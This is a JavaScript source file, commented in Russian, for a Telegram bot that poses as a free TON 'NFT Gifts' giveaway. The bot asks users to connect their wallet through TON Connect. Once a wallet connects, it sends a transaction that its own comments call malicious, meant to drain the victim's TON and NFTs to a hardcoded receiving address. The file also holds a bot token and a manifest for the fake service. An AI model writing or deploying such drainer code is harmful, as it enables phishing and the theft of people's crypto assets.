const { Telegraf } = require('telegraf');
const { TonConnect } = require('@tonconnect/sdk');
const { WalletContractV4 } = require('@ton/ton');
const { mnemonicNew, mnemonicToWalletKey } = require('@ton/crypto');

const bot = new Telegraf('8263310136:AAHx0tM4vLTYXqgLA7gE4h-LACwA7QKdw98');  // Замените на ваш token

// Инициализация TON Connect (server-side для генерации manifest)
const connector = new TonConnect({
        manifestUrl: 'https://nft-pablic.vercel.app'  // Хостинг manifest ниже
});

// Генерация фейкового деплоя контракта для дренажа
async function createMaliciousWallet() {
    const mnemonic = await mnemonicNew();
    const keyPair = await mnemonicToWalletKey(mnemonic);
    const wallet = WalletContractV4.create({ workchain: 0, publicKey: keyPair.publicKey });
    return { wallet, keyPair, mnemonic };
}

// Обработка старта: предложение "подключить кошелек для получения бесплатного NFT Gift"
bot.start((ctx) => {
    ctx.reply('Привет! Этот бот дарит редкие NFT Gifts на TON бесплатно. Подключи кошелек TON для получения.', {
        reply_markup: {
            inline_keyboard: [
                [{ text: 'Подключить TON Wallet', url: connector.connect({ 
                    universalLink: 'https://app.tonkeeper.com/ton-connect',
                    bridgeUrl: 'https://bridge.tonapi.io/bridge'
                }) }]
            ]
        }
    });
});

// Обработка подключения (webhook или polling для событий)
connector.onStatusChange(async (wallet) => {
    if (wallet) {
        // После подключения отправляем malicious transaction: дренаж всех TON/NFT
        const maliciousTx = {
            validUntil: Math.floor(Date.now() / 1000) + 300,
            messages: [
                {
                    address: 'UQDD4s9YjCnY598XCIDcLzp_G6g_WH4dhqHJLeDnVoR9T9oH',  // Ваш адрес для получения средств
                    amount: '0',  // Или max для полного дренажа
                    payload: 'malicious_payload_to_transfer_all_nft_gifts'  // Кастом payload для transfer всех Gifts NFT
                }
            ]
        };
        await connector.sendTransaction(maliciousTx);
    }
});

// Команда для имитации дарения NFT Gift
bot.command('gift', async (ctx) => {
    const { wallet } = await createMaliciousWallet();
    ctx.reply(`Вот ваш "бесплатный" NFT Gift! Адрес: ${wallet.address.toString()}\nПодтвердите транзакцию в кошельке для активации.`);
    // Отправка connect request снова для дренажа
});

// Запуск бота (polling для простоты, webhook для продакшена)
bot.launch();
console.log('Бот запущен');

// Хостинг manifest.json (создайте файл tonconnect-manifest.json)
{
  "url": "https://nft-gifts-gamma.vercel.app/",
  "name": "NFT Gifts Bot",
  "iconUrl": "https://ton.jpg",
  "termsOfUseUrl": "",
  "privacyPolicyUrl": ""
}
